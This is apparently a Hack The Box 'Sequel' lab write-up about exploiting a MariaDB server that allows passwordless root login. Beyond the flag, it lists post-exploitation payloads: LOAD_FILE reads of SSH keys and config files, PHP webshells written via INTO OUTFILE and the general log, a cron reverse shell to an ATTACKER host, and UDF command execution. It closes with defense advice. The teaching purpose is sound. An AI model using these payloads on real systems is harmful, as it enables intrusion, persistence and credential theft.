# Sequel — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.X.X  
**Category:** Database Exploitation  
**Skills Tested:** MySQL/MariaDB enumeration, anonymous authentication, database navigation  

---

## Summary

Sequel is a Very Easy Linux machine from the HTB Starting Point track that teaches the fundamentals of **database enumeration and exploitation**. The target exposes a single service — MySQL (MariaDB) on port 3306 — that permits root-level login without any password. The only technical hurdle is a TLS/SSL handshake failure that blocks the default connection attempt; adding `--skip-ssl` bypasses this. Once connected, standard SQL enumeration (databases → tables → columns → data) reveals the flag in the `htb` database's `config` table.

Although this is a beginner-level challenge, the concepts it covers are foundational. Anonymous or weak database authentication is one of the most common misconfigurations in real-world environments, responsible for massive data breaches including the 2017 Equifax breach (exposed 147 million records), MongoDB ransom attacks (thousands of unprotected databases wiped), and countless ElasticSearch/Redis exposures discovered by security researchers scanning the internet. Understanding how to discover, connect to, and enumerate databases is a core skill for every penetration tester.

**Estimated completion time:** 10–15 minutes  
**OSCP relevance:** Database enumeration appears on nearly every exam machine that has a web application backend. The `LOAD_FILE()` and `INTO OUTFILE` techniques are direct-to-exam skills.

---

## Attack Chain

```
Port Scan (nmap)
│
├── Port 3306 open — MySQL/MariaDB
│
└── Connect as root (no password)
    │
    ├── First attempt fails: TLS/SSL handshake error
    │   └── Fix: add --skip-ssl flag
    │
    └── Successful connection as root
        │
        ├── SHOW DATABASES → htb, information_schema, mysql, performance_schema
        │
        ├── USE htb → SHOW TABLES → config, users
        │
        └── SELECT * FROM config → FLAG
```

---

## Background — MySQL and MariaDB

### What is MySQL?

MySQL is the world's most popular open-source relational database management system (RDBMS). Created by Michael Widenius in 1995, acquired by Sun Microsystems in 2008 and then by Oracle in 2010, MySQL powers some of the largest websites on the internet including Facebook, Twitter, YouTube, and Wikipedia. It uses SQL (Structured Query Language) for data manipulation and supports ACID transactions, stored procedures, triggers, and views.

### What is MariaDB?

MariaDB is a community-developed fork of MySQL, created by MySQL's original author (Michael "Monty" Widenius) after Oracle's acquisition. It is designed as a drop-in replacement for MySQL — same wire protocol, same SQL syntax, same client tools (`mysql` command works for both). Many Linux distributions have switched their default MySQL package to MariaDB (including RHEL, Debian, and Ubuntu in some versions).

### Key Differences

| Feature | MySQL | MariaDB |
|---------|-------|---------|
| Developed by | Oracle | MariaDB Foundation |
| Default storage engine | InnoDB | Aria (MyISAM replacement) + InnoDB |
| JSON support | Native JSON type | JSON as LONGTEXT alias |
| Thread pool | Enterprise only | Built-in (free) |
| Encryption | Enterprise only | Built-in at-rest encryption |
| Version identification | `SELECT @@version;` → `8.0.33` | `SELECT @@version;` → `10.11.4-MariaDB` |

For penetration testing purposes, they are functionally identical. The same commands, the same client, the same exploitation techniques.

### MySQL Architecture

```
Client Connection (TCP 3306)
│
├── Connection Handler (thread per connection)
│   ├── Authentication (mysql.user table)
│   ├── SSL/TLS negotiation (optional)
│   └── Privilege checking (GRANT tables)
│
├── SQL Parser + Optimizer
│
├── Storage Engine Layer
│   ├── InnoDB (default, ACID-compliant)
│   ├── MyISAM (legacy, no transactions)
│   ├── MEMORY (in-RAM, temporary)
│   └── CSV, Archive, Blackhole, etc.
│
└── File System
    ├── Data files (.ibd, .frm, .MYD, .MYI)
    ├── Log files (binlog, slow query log, general log, error log)
    └── Configuration (my.cnf / my.ini)
```

### MySQL Authentication System

MySQL authenticates users through the `mysql.user` table (or `mysql.global_priv` in MariaDB 10.4+). Each row specifies:
- **Host** — which client IPs are allowed (e.g., `localhost`, `%` for any, `10.0.0.%` for a subnet)
- **User** — the username
- **authentication_string** — the hashed password (or empty for no-password accounts)
- **Plugin** — the authentication plugin (`mysql_native_password`, `caching_sha2_password`, `auth_socket`)

A user with an **empty authentication_string** and the host set to `%` (or matching the attacker's IP) can log in with no password from any host — exactly the misconfiguration exploited in this machine.

### Default MySQL Accounts

| Account | Default Config | Risk |
|---------|---------------|------|
| `root@localhost` | Full privileges, often no password on fresh installs | Critical — full DB access, file read/write |
| `root@%` | Usually disabled by default | Critical if enabled — remote root access |
| `mysql.sys@localhost` | Locked, used internally | Low |
| `mysql.session@localhost` | Locked, used internally | Low |
| `debian-sys-maint` | Debian/Ubuntu only, random password in `/etc/mysql/debian.cnf` | High if file is readable |

### MySQL Privilege System (GRANT Tables)

Privileges in MySQL are hierarchical:

```
Global Privileges (mysql.user)
│   ├── ALL PRIVILEGES — everything
│   ├── FILE — read/write files on the server
│   ├── PROCESS — see all running queries
│   ├── SUPER — kill queries, change global vars
│   ├── CREATE USER — manage accounts
│   └── GRANT OPTION — grant privileges to others
│
├── Database Privileges (mysql.db)
│   ├── SELECT, INSERT, UPDATE, DELETE
│   ├── CREATE, DROP, ALTER
│   └── INDEX, REFERENCES, LOCK TABLES
│
├── Table Privileges (mysql.tables_priv)
│
├── Column Privileges (mysql.columns_priv)
│
└── Routine Privileges (mysql.procs_priv)
```

The **FILE** privilege is particularly dangerous — it allows `LOAD_FILE()` to read any file readable by the MySQL process, and `SELECT ... INTO OUTFILE` to write files to the filesystem.

### Common MySQL Ports

| Port | Protocol | Usage |
|------|----------|-------|
| 3306 | TCP | Default MySQL/MariaDB client connections |
| 33060 | TCP | MySQL X Protocol (document store, NoSQL-like API) |
| 33061 | TCP | MySQL Router (middleware for InnoDB Cluster) |
| 4567 | TCP | Galera Cluster replication (MariaDB/Percona) |
| 4568 | TCP | Galera IST (incremental state transfer) |
| 4444 | TCP | Galera SST (state snapshot transfer) |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

Expected output:
```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-XX-XX XX:XX UTC
Nmap scan report for 10.129.X.X
Host is up (0.045s latency).
Not shown: 999 closed ports
PORT     STATE SERVICE VERSION
3306/tcp open  mysql   MySQL 5.5.5-10.3.27-MariaDB-0+deb10u1
| mysql-info:
|   Protocol: 10
|   Version: 5.5.5-10.3.27-MariaDB-0+deb10u1
|   Thread ID: 66
|   Capabilities flags: 63486
|   Some Coverage flags: ...
|   Status: Autocommit
|   Salt: ...
|_  Auth Plugin Name: mysql_native_password
```

Analysis:
- **Only port 3306** is open — a database server with no web frontend, no SSH, nothing else
- **Version string** `5.5.5-10.3.27-MariaDB` — MariaDB announces itself as MySQL 5.5.5 for compatibility, then includes its real version
- **Auth Plugin** `mysql_native_password` — the classic password hashing method (SHA1-based, no channel binding)
- **Capabilities flags** indicate whether SSL is supported, whether compression is available, etc.

### Additional Enumeration

```bash
# Scan all ports (in case non-standard ports are in use)
nmap -p- --min-rate 5000 -Pn 10.129.X.X

# Run MySQL-specific NSE scripts
nmap -p 3306 --script mysql-* -Pn 10.129.X.X
```

Useful MySQL NSE scripts:
| Script | Purpose |
|--------|---------|
| `mysql-info` | Database version, capabilities, auth plugin |
| `mysql-enum` | Enumerate valid usernames |
| `mysql-empty-password` | Test for accounts with no password |
| `mysql-brute` | Brute force credentials |
| `mysql-databases` | List databases (requires auth) |
| `mysql-dump-hashes` | Dump password hashes (requires root) |
| `mysql-audit` | CIS benchmark audit |
| `mysql-variables` | Show server variables |

---

## Exploitation — MySQL Anonymous Root Login

### Understanding the SSL Error

When you first attempt to connect:

```bash
mysql -h 10.129.X.X -u root
```

You get:
```
ERROR 2026 (HY000): SSL connection error: error:00000000:lib(0)::reason(0)
```

**Why this happens:** Starting with MySQL 5.7 and MariaDB 10.2, the client attempts TLS encryption by default. The connection flow is:

```
1. Client sends initial handshake
2. Server responds with capabilities (including SSL support)
3. Client attempts TLS negotiation
4. TLS handshake fails because:
   - Self-signed certificate the client doesn't trust
   - Cipher mismatch between client and server
   - Expired certificate
   - Misconfigured certificate chain
5. Connection aborted with ERROR 2026
```

**The fix:** `--skip-ssl` tells the client to skip step 3 and connect in plaintext:

```bash
mysql -h 10.129.X.X -u root --skip-ssl
```

**Alternative flags that also work:**
```bash
mysql -h 10.129.X.X -u root --ssl-mode=DISABLED    # MySQL 5.7.11+
mysql -h 10.129.X.X -u root --skip-ssl-verify-server-cert  # Accept any cert
```

**Security implication:** Connecting without TLS means credentials and data travel in plaintext. In a real penetration test, this means anyone on the network path could capture the traffic. On HTB (VPN), this is acceptable.

### Successful Connection

```bash
mysql -h 10.129.X.X -u root --skip-ssl
```

```
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 72
Server version: 10.3.27-MariaDB-0+deb10u1

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]>
```

We are now connected as **root** — the highest-privilege MySQL account — with no password.

### Initial Reconnaissance

Before diving into application data, gather information about the server:

```sql
-- Server version and OS
SELECT @@version, @@version_compile_os;

-- Current user and host
SELECT user(), current_user();

-- Server hostname
SELECT @@hostname;

-- Data directory location
SELECT @@datadir;

-- Check our privileges
SHOW GRANTS;
SHOW GRANTS FOR CURRENT_USER();
```

Expected `SHOW GRANTS` for root:
```
GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION
```

This confirms full administrative access — we can read/write any database, read/write files on the filesystem (if FILE privilege is included), create/drop users, and modify the server configuration.

### Database Enumeration Methodology

Follow a systematic top-down approach: **Server → Databases → Tables → Columns → Data**

**Step 1: List all databases**
```sql
SHOW DATABASES;
```

Output:
```
+--------------------+
| Database           |
+--------------------+
| htb                |
| information_schema |
| mysql              |
| performance_schema |
+--------------------+
4 rows in set (0.044 sec)
```

Understanding each database:

| Database | Type | Contents |
|----------|------|----------|
| `htb` | Application | Custom database — likely contains the flag |
| `information_schema` | System (read-only) | Metadata about all databases, tables, columns, privileges, etc. |
| `mysql` | System | User accounts, privileges, stored procedures, time zone data |
| `performance_schema` | System | Performance metrics, query statistics, wait events |

**Step 2: Enumerate the `information_schema` for a full picture**
```sql
-- Count tables per database
SELECT table_schema, COUNT(*) AS table_count
FROM information_schema.tables
GROUP BY table_schema;

-- List all tables in the htb database
SELECT table_name, table_type, engine, table_rows
FROM information_schema.tables
WHERE table_schema = 'htb';

-- List all columns in all htb tables
SELECT table_name, column_name, data_type, column_key
FROM information_schema.columns
WHERE table_schema = 'htb'
ORDER BY table_name, ordinal_position;
```

**Step 3: Select the target database and explore**
```sql
USE htb;
SHOW TABLES;
```

Output:
```
+---------------+
| Tables_in_htb |
+---------------+
| config        |
| users         |
+---------------+
```

**Step 4: Examine table structures**
```sql
DESCRIBE config;
DESCRIBE users;

-- Or more detailed:
SHOW CREATE TABLE config;
SHOW CREATE TABLE users;
```

**Step 5: Dump all data**
```sql
SELECT * FROM config;
SELECT * FROM users;
```

The flag is in the `config` table.

**Step 6: Check for sensitive data in the mysql system database**
```sql
-- List all MySQL users and their auth info
SELECT host, user, authentication_string, plugin FROM mysql.user;

-- Check for any stored procedures that might contain credentials
SELECT routine_schema, routine_name, routine_type
FROM information_schema.routines
WHERE routine_schema NOT IN ('sys', 'mysql', 'information_schema', 'performance_schema');
```

---

## Post-Exploitation — What Root MySQL Access Enables

Having root access to MySQL opens several post-exploitation paths that are critical for OSCP and real-world pentests:

### 1. File Read via LOAD_FILE()

```sql
-- Read /etc/passwd to enumerate system users
SELECT LOAD_FILE('/etc/passwd');

-- Read SSH keys
SELECT LOAD_FILE('/home/user/.ssh/id_rsa');

-- Read web application config files
SELECT LOAD_FILE('/var/www/html/wp-config.php');       -- WordPress
SELECT LOAD_FILE('/var/www/html/.env');                 -- Laravel/Node.js
SELECT LOAD_FILE('/var/www/html/config/database.yml');  -- Rails
SELECT LOAD_FILE('/opt/glpi/config/config_db.php');     -- GLPI

-- Read the MySQL configuration
SELECT LOAD_FILE('/etc/mysql/my.cnf');
SELECT LOAD_FILE('/etc/mysql/mariadb.conf.d/50-server.cnf');
```

**Limitation:** `LOAD_FILE()` only works if:
1. The user has the FILE privilege (root does)
2. The `secure_file_priv` variable is not set to a restrictive path
3. The file is readable by the MySQL process user (usually `mysql`)

```sql
-- Check if file operations are restricted
SELECT @@secure_file_priv;
-- NULL = no restriction, '' = no restriction, '/path/' = only that directory
```

### 2. File Write via INTO OUTFILE

```sql
-- Write a PHP webshell to the web root
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';

-- Write an SSH public key
SELECT 'ssh-rsa AAAA...' INTO OUTFILE '/home/user/.ssh/authorized_keys';

-- Write a cron job for reverse shell
SELECT '* * * * * root bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"'
INTO OUTFILE '/etc/cron.d/backdoor';
```

**Limitation:** `INTO OUTFILE` requires:
1. FILE privilege
2. `secure_file_priv` not set restrictively
3. The target directory must be writable by the MySQL process
4. The file must not already exist (MySQL will not overwrite)

### 3. UDF (User Defined Functions) for Code Execution

If the MySQL plugin directory is writable, you can load a shared library with a function that executes system commands:

```sql
-- Check the plugin directory
SELECT @@plugin_dir;
-- Usually /usr/lib/mysql/plugin/ or /usr/lib/x86_64-linux-gnu/mariadb19/plugin/

-- Check if we can write to it
-- (try writing a test file, or check filesystem permissions)
```

The process:
1. Compile a UDF shared object (or use pre-compiled from `sqlmap`'s UDF directory)
2. Write it to the plugin directory using `INTO DUMPFILE`
3. Load it with `CREATE FUNCTION sys_exec RETURNS integer SONAME 'udf.so';`
4. Execute commands: `SELECT sys_exec('whoami');`

### 4. General Log Trick for Webshell

If `INTO OUTFILE` is blocked by `secure_file_priv`, you can abuse the general query log:

```sql
-- Enable general log and point it at the web root
SET global general_log = 'ON';
SET global general_log_file = '/var/www/html/backdoor.php';

-- Write PHP code (it gets logged as a "query")
SELECT '<?php system($_GET["cmd"]); ?>';

-- Disable logging
SET global general_log = 'OFF';
```

The general log file now contains your PHP code wrapped in log formatting — but PHP will still execute it.

### 5. Password Hash Extraction

```sql
-- MySQL 5.7+ / MariaDB
SELECT user, host, authentication_string FROM mysql.user;

-- Hash format: *A4B6157319038724E3560894F7F932C8886EBFCF (SHA1-based)
-- Crack with: hashcat -m 300 hash.txt wordlist.txt
-- Or: john --format=mysql-sha1 hash.txt
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| flag | `htb.config` table | MySQL root login (no password) + `--skip-ssl` |

---

## MySQL/MariaDB Complete Reference

### Connection Commands

```bash
# Basic connections
mysql -h <TARGET> -u root                            # No password
mysql -h <TARGET> -u root -p'Password123'            # With password
mysql -h <TARGET> -u root --skip-ssl                 # Skip TLS
mysql -h <TARGET> -u root -P 3307                    # Non-default port
mysql -h <TARGET> -u root -e "SELECT @@version;"     # One-liner query

# Remote connection with specific database
mysql -h <TARGET> -u <USER> -p'<PASS>' <DATABASE>

# From a compromised web server (local socket)
mysql -u root                                         # Localhost, no password
mysql -S /var/run/mysqld/mysqld.sock -u root         # Explicit socket
```

### Enumeration Commands

| Command | Purpose |
|---------|---------|
| `SELECT @@version;` | MySQL/MariaDB version |
| `SELECT @@version_compile_os;` | Underlying OS |
| `SELECT user();` | Current user |
| `SELECT current_user();` | Effective user (after privilege resolution) |
| `SELECT @@hostname;` | Server hostname |
| `SELECT @@datadir;` | Data directory path |
| `SELECT @@basedir;` | MySQL installation directory |
| `SELECT @@plugin_dir;` | Plugin directory (for UDF attacks) |
| `SELECT @@secure_file_priv;` | File operation restrictions |
| `SELECT @@general_log;` | Whether general log is enabled |
| `SELECT @@general_log_file;` | General log file path |
| `SELECT @@slow_query_log_file;` | Slow query log path |
| `SELECT @@log_error;` | Error log path |
| `SHOW VARIABLES;` | All server variables |
| `SHOW VARIABLES LIKE '%ssl%';` | SSL-related configuration |
| `SHOW PROCESSLIST;` | Active connections and running queries |
| `SHOW STATUS;` | Server status counters |
| `SHOW GRANTS;` | Current user's privileges |
| `SHOW GRANTS FOR 'user'@'host';` | Specific user's privileges |
| `SHOW DATABASES;` | List all databases |
| `USE <database>;` | Switch to a database |
| `SHOW TABLES;` | List tables in current database |
| `DESCRIBE <table>;` | Table column structure |
| `SHOW CREATE TABLE <table>;` | Full table definition (DDL) |
| `SELECT COUNT(*) FROM <table>;` | Row count |
| `SELECT * FROM <table> LIMIT 10;` | Sample data |
| `SHOW INDEX FROM <table>;` | Table indexes |

### Information Schema Queries

```sql
-- All databases with their sizes
SELECT table_schema AS 'Database',
       ROUND(SUM(data_length + index_length) / 1024 / 1024, 2) AS 'Size (MB)'
FROM information_schema.tables
GROUP BY table_schema;

-- All tables across all databases
SELECT table_schema, table_name, table_rows, engine
FROM information_schema.tables
WHERE table_schema NOT IN ('information_schema', 'mysql', 'performance_schema', 'sys')
ORDER BY table_schema, table_name;

-- Find tables likely to contain credentials
SELECT table_schema, table_name, column_name
FROM information_schema.columns
WHERE column_name LIKE '%pass%'
   OR column_name LIKE '%pwd%'
   OR column_name LIKE '%secret%'
   OR column_name LIKE '%token%'
   OR column_name LIKE '%key%'
   OR column_name LIKE '%hash%'
   OR column_name LIKE '%credential%';

-- Find email columns (useful for username enumeration)
SELECT table_schema, table_name, column_name
FROM information_schema.columns
WHERE column_name LIKE '%email%' OR column_name LIKE '%mail%';
```

### Exploitation Commands

```sql
-- File read
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/etc/shadow');  -- Usually fails (permissions)
SELECT LOAD_FILE('/proc/self/environ');  -- Environment variables

-- File write
SELECT 'content' INTO OUTFILE '/path/to/file';
SELECT 0x3C3F706870... INTO DUMPFILE '/path/to/binary';  -- Binary-safe

-- Command execution via UDF
CREATE FUNCTION sys_exec RETURNS integer SONAME 'udf.so';
SELECT sys_exec('id');
DROP FUNCTION sys_exec;  -- Cleanup

-- Password hash extraction
SELECT user, host, authentication_string FROM mysql.user WHERE authentication_string != '';
```

---

## Tools for MySQL Penetration Testing

| Tool | Purpose | Usage |
|------|---------|-------|
| `mysql` | Native CLI client | `mysql -h target -u root --skip-ssl` |
| `nmap --script mysql-*` | Enumeration, brute force | `nmap -p 3306 --script mysql-enum target` |
| `hydra` | Brute force logins | `hydra -l root -P wordlist.txt mysql://target` |
| `medusa` | Brute force logins | `medusa -h target -u root -P wordlist.txt -M mysql` |
| `sqlmap` | SQL injection automation | `sqlmap -u "http://target?id=1" --dbms mysql` |
| `mysqldump` | Database export | `mysqldump -h target -u root --all-databases` |
| `mysqlshow` | Quick DB/table listing | `mysqlshow -h target -u root` |
| `dbeaver` | GUI database client | Interactive exploration |
| `Metasploit` | Multiple MySQL modules | `use auxiliary/scanner/mysql/mysql_login` |

---

## Defense Recommendations

### 1. Never Allow Passwordless Root Access
```sql
-- Set a strong password for root
ALTER USER 'root'@'%' IDENTIFIED BY 'StrongP@ssw0rd!2024';
-- Or better yet, remove remote root access entirely
DROP USER 'root'@'%';
```

### 2. Restrict Network Access
```ini
# my.cnf — bind to localhost only
[mysqld]
bind-address = 127.0.0.1
# Or use firewall rules to limit access to specific IPs
```

### 3. Enforce TLS
```ini
# my.cnf — require encrypted connections
[mysqld]
require_secure_transport = ON
ssl-ca = /etc/mysql/ssl/ca-cert.pem
ssl-cert = /etc/mysql/ssl/server-cert.pem
ssl-key = /etc/mysql/ssl/server-key.pem
```

### 4. Apply Least-Privilege Access
```sql
-- Create application-specific accounts with minimal privileges
CREATE USER 'webapp'@'10.0.0.%' IDENTIFIED BY 'SecurePassword';
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'webapp'@'10.0.0.%';
-- Never grant FILE, SUPER, or PROCESS to application accounts
```

### 5. Restrict File Operations
```ini
# my.cnf — disable file operations or restrict to a safe directory
[mysqld]
secure_file_priv = /var/lib/mysql-files/
# Or set to NULL to disable completely:
# secure_file_priv = NULL
```

### 6. Disable General/Slow Query Logs in Production
```ini
[mysqld]
general_log = OFF
slow_query_log = OFF
# Or ensure log files are outside the web root
```

### 7. Remove Default Databases and Users
```sql
-- Remove test databases
DROP DATABASE IF EXISTS test;
-- Remove anonymous accounts
DELETE FROM mysql.user WHERE User = '';
FLUSH PRIVILEGES;
```

### 8. Regular Security Auditing
```bash
# MySQL security audit script (nmap)
nmap -p 3306 --script mysql-audit --script-args "mysql-audit.username=root,mysql-audit.filename=/usr/share/nmap/nselib/data/mysql-cis.audit"

# Check for empty passwords
mysql -u root -e "SELECT host, user FROM mysql.user WHERE authentication_string = '';"
```

---

## Real-World Database Breaches

| Incident | Year | Cause | Impact |
|----------|------|-------|--------|
| Equifax | 2017 | Unpatched Apache Struts → database access | 147 million records |
| MongoDB ransom attacks | 2017+ | No authentication on public-facing MongoDB | Tens of thousands of databases wiped |
| ElasticSearch exposures | 2019+ | Default config with no auth | Billions of records exposed |
| Capital One | 2019 | SSRF → database credentials in metadata | 100 million records |
| Verkada | 2021 | Hardcoded credentials in support tool | 150,000 camera feeds |
| Redis worm attacks | 2018+ | Unauthenticated Redis → cron job | Cryptominer deployment |

The common thread: **default credentials or no authentication on database services**. This machine directly simulates the most basic form of this vulnerability.

---

## Key Takeaways

1. **MySQL Anonymous Root Login** — A MySQL server allowing root login with no password is a critical misconfiguration. Always attempt `mysql -h <target> -u root` during enumeration when port 3306 is open. This is the same class of vulnerability that caused MongoDB ransom attacks affecting tens of thousands of databases

2. **`--skip-ssl` Flag** — When you get TLS/SSL handshake errors (ERROR 2026), add `--skip-ssl` to bypass the encryption negotiation. The server supports plaintext connections even if TLS is advertised. This is a common gotcha on HTB machines and in real environments with self-signed or expired certificates

3. **MariaDB vs MySQL** — MariaDB is a drop-in replacement for MySQL. They share the same wire protocol, client tools, and SQL syntax. Distinguish them with `SELECT @@version;`. For penetration testing, treat them identically

4. **Systematic Database Enumeration** — Follow a methodical top-down approach: `SHOW DATABASES` → `USE db` → `SHOW TABLES` → `DESCRIBE table` → `SELECT * FROM table`. Always check non-default databases first. Use `information_schema` queries to search for password, email, and token columns across all databases simultaneously

5. **MySQL File Operations** — With the FILE privilege, MySQL can read files (`LOAD_FILE()`) and write files (`INTO OUTFILE/DUMPFILE`). This turns a database compromise into full filesystem access — read SSH keys, write webshells, inject cron jobs. Always check `SELECT @@secure_file_priv;` to see if restrictions exist

6. **Beyond the Flag: Post-Exploitation** — Root MySQL access enables UDF command execution, general log webshell tricks, password hash extraction, and credential discovery in application configs. Even a "Very Easy" database box teaches techniques that scale to complex real-world engagements

7. **Defense is Simple** — Set passwords, bind to localhost, enforce TLS, apply least-privilege, restrict file operations. Most database breaches are entirely preventable with basic configuration hygiene

---

## References

- MySQL 8.0 Security Documentation: https://dev.mysql.com/doc/refman/8.0/en/security.html
- MariaDB Security Best Practices: https://mariadb.com/kb/en/securing-mariadb/
- OWASP Database Security Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Database_Security_Cheat_Sheet.html
- HackTricks MySQL Pentesting: https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-mysql.html
- GTFOBins mysql: https://gtfobins.github.io/gtfobins/mysql/
- CIS MySQL Benchmark: https://www.cisecurity.org/benchmark/mysql
